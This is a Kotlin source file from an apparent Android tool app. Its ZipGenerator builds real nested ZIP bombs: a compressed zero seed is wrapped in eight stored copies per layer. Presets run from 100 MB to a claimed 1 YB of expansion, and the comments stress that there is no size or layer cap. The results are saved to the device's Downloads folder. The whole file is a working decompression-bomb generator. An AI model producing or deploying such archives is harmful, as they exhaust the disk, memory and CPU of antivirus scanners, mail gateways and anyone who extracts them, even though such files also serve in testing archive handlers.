package com.erikraft.tool.zipbomb

import android.content.ContentValues
import android.content.Context
import android.net.Uri
import android.os.Build
import android.os.Environment
import android.provider.MediaStore
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.currentCoroutineContext
import kotlinx.coroutines.ensureActive
import kotlinx.coroutines.withContext
import java.io.BufferedOutputStream
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.FileOutputStream
import java.io.OutputStream
import java.math.BigInteger
import java.util.zip.Deflater
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

data class ZipPreset(
    val id: String,
    val title: String,
    val targetLabel: String,
    val targetBytes: BigInteger,
)

data class GeneratedArchive(
    val displayName: String,
    val displayPath: String,
    val uri: Uri?,
)

/**
 * Builds real ZIP bombs for the Zip Bomb module.
 *
 * Every preset produces an actual recursive bomb: a compressed zero seed is wrapped in
 * [FAN_OUT] copies per layer, and each copy is a real ZIP. Extracting the result recursively
 * yields `seed × fanOut^layers` bytes. Layers are added until the requested target is reached,
 * with no artificial size or layer cap; the only stopping conditions are the device's own
 * storage, CPU and time, and the generator reports the expansion it really achieved.
 */
object ZipGenerator {
    private const val CHUNK = 1 shl 20
    private const val FAN_OUT = 8

    /** Keep a small safety margin so the final layer can still be written and copied. */
    private const val DISK_SAFETY_BYTES = 32L * 1024 * 1024

    val presets: List<ZipPreset> = listOf(
        preset("light", "Light", "100 MB", 100L),
        preset("medium", "Medium", "1 GB", 1024L),
        preset("heavy", "Heavy", "10 GB", 10L * 1024L),
        preset("extreme", "Extreme", "50 GB", 50L * 1024L),
        preset("mega_extreme", "Mega Extreme", "1 TB", 1024L * 1024L),
        preset("mega_ultra_extreme", "Mega Ultra Extreme", "1 PB", 1024L * 1024L * 1024L),
        preset("giga_extreme", "Giga Extreme", "1 EB", 1024L * 1024L * 1024L * 1024L),
        ZipPreset(
            id = "tera_extreme",
            title = "Tera Extreme",
            targetLabel = "1 ZB",
            targetBytes = BigInteger.valueOf(1024L).pow(7),
        ),
        ZipPreset(
            id = "peta_extreme",
            title = "Peta Extreme",
            targetLabel = "1 YB",
            targetBytes = BigInteger.valueOf(1024L).pow(8),
        ),
    )

    private fun preset(id: String, title: String, label: String, factor: Long): ZipPreset =
        ZipPreset(
            id = id,
            title = title,
            targetLabel = label,
            targetBytes = BigInteger.valueOf(factor).multiply(BigInteger.valueOf(1024L).pow(2)),
        )

    suspend fun generate(
        context: Context,
        preset: ZipPreset,
        onLog: (String) -> Unit,
        onProgress: (written: Long, total: Long, fraction: Float) -> Unit,
    ): Result<GeneratedArchive> = withContext(Dispatchers.IO) {
        val result = runCatching {
            val name = "dolphy-zipbomb-${preset.id}-${System.currentTimeMillis()}.zip"
            val target = openTarget(context, name)
            try {
                writeRealArchive(context, preset, target.stream, onLog, onProgress)
                target.finish()
                onLog("Arquivo salvo em ${target.displayPath}")
                GeneratedArchive(name, target.displayPath, target.uri)
            } catch (throwable: Throwable) {
                runCatching { target.abort() }
                throw throwable
            }
        }
        // Cancellation must cancel the caller instead of being reported as a generation failure.
        (result.exceptionOrNull() as? CancellationException)?.let { throw it }
        result
    }

    private suspend fun writeRealArchive(
        context: Context,
        preset: ZipPreset,
        stream: OutputStream,
        onLog: (String) -> Unit,
        onProgress: (Long, Long, Float) -> Unit,
    ) {
        onLog("Modo real: construindo bomba ZIP aninhada, sem limite artificial.")
        onLog("Alvo de expansão: ${preset.targetLabel}.")
        val coroutineContext = currentCoroutineContext()
        val workDir = File(context.cacheDir, "zipbomb-${System.nanoTime()}").apply { mkdirs() }
        var expansion = BigInteger.valueOf(CHUNK.toLong())
        var layers = 0
        try {
            var current = File(workDir, "layer-0.zip").also { it.writeBytes(buildSeedLayer()) }
            while (expansion < preset.targetBytes) {
                coroutineContext.ensureActive()
                val nextExpansion = expansion.multiply(BigInteger.valueOf(FAN_OUT.toLong()))
                // The next layer stores FAN_OUT raw copies, so it grows by roughly that factor.
                val estimate = current.length() * FAN_OUT + FAN_OUT * 512L
                val usable = workDir.usableSpace
                if (usable in 1 until estimate + DISK_SAFETY_BYTES) {
                    onLog(
                        "Armazenamento insuficiente para a próxima camada " +
                            "(${formatBytes(BigInteger.valueOf(estimate))} livres: " +
                            "${formatBytes(BigInteger.valueOf(usable))}). " +
                            "Finalizando com a expansão real alcançada.",
                    )
                    break
                }
                val next = File(workDir, "layer-${layers + 1}.zip")
                FileOutputStream(next).use { fileOut ->
                    Zip64Writer.writeStoredCopies(
                        stream = fileOut,
                        source = current,
                        copies = FAN_OUT,
                        nameFor = { index -> "camada-${layers + 1}/copia-$index.zip" },
                        ensureActive = { coroutineContext.ensureActive() },
                    )
                }
                current.delete()
                current = next
                expansion = nextExpansion
                layers++
                onLog(
                    "Camada $layers pronta: expansão real ${formatBytes(expansion)} · " +
                        "${formatBytes(BigInteger.valueOf(current.length()))} em disco",
                )
                val fraction = expansion.toDouble() / preset.targetBytes.toDouble()
                onProgress(0, 0, fraction.coerceIn(0.0, 1.0).toFloat())
            }

            onLog("Copiando a bomba final para Downloads…")
            current.inputStream().use { input -> input.copyTo(stream, 1 shl 16) }
            onProgress(1, 1, 1f)
            onLog(
                "Bomba real pronta: ${formatBytes(expansion)} ao extrair · " +
                    "${formatBytes(BigInteger.valueOf(current.length()))} em disco · " +
                    "$layers camadas.",
            )
        } finally {
            workDir.deleteRecursively()
        }
    }

    private fun buildSeedLayer(): ByteArray {
        val out = ByteArrayOutputStream()
        ZipOutputStream(out).use { zip ->
            zip.setLevel(Deflater.BEST_COMPRESSION)
            zip.putNextEntry(ZipEntry("seed.bin"))
            zip.write(ByteArray(CHUNK))
            zip.closeEntry()
        }
        return out.toByteArray()
    }

    private fun openTarget(context: Context, name: String): OutputTarget {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val values = ContentValues().apply {
                put(MediaStore.Downloads.DISPLAY_NAME, name)
                put(MediaStore.Downloads.MIME_TYPE, "application/zip")
                put(
                    MediaStore.Downloads.RELATIVE_PATH,
                    "${Environment.DIRECTORY_DOWNLOADS}/DolphyZipBombs",
                )
                put(MediaStore.Downloads.IS_PENDING, 1)
            }
            val collection = MediaStore.Downloads.getContentUri(MediaStore.VOLUME_EXTERNAL_PRIMARY)
            val uri = context.contentResolver.insert(collection, values)
                ?: error("MediaStore recusou a criação do arquivo.")
            val stream = context.contentResolver.openOutputStream(uri)
                ?: error("Não foi possível abrir o arquivo de destino.")
            return OutputTarget(
                uri = uri,
                displayPath = "Downloads/DolphyZipBombs/$name",
                file = null,
                stream = stream,
                onFinish = {
                    val done = ContentValues().apply { put(MediaStore.Downloads.IS_PENDING, 0) }
                    context.contentResolver.update(uri, done, null, null)
                },
                onAbort = { context.contentResolver.delete(uri, null, null) },
            )
        }

        val directory = File(
            Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS),
            "DolphyZipBombs",
        )
        if (!directory.exists() && !directory.mkdirs()) {
            error("Não foi possível criar a pasta de destino.")
        }
        val file = File(directory, name)
        return OutputTarget(
            uri = null,
            displayPath = file.absolutePath,
            file = file,
            stream = FileOutputStream(file),
            onFinish = {},
            onAbort = { runCatching { file.delete() } },
        )
    }

    fun formatBytes(bytes: BigInteger): String {
        val units = listOf("B", "KB", "MB", "GB", "TB", "PB", "EB", "ZB", "YB")
        var value = bytes.toDouble()
        var index = 0
        while (value >= 1024.0 && index < units.lastIndex) {
            value /= 1024.0
            index++
        }
        return "%.1f %s".format(java.util.Locale.US, value, units[index])
    }

    private class OutputTarget(
        val uri: Uri?,
        val displayPath: String,
        val file: File?,
        val stream: OutputStream,
        val onFinish: () -> Unit,
        val onAbort: () -> Unit,
    ) {
        fun finish() {
            runCatching { stream.flush() }
            runCatching { stream.close() }
            runCatching { onFinish() }
        }

        fun abort() {
            runCatching { stream.close() }
            runCatching { onAbort() }
        }
    }
}
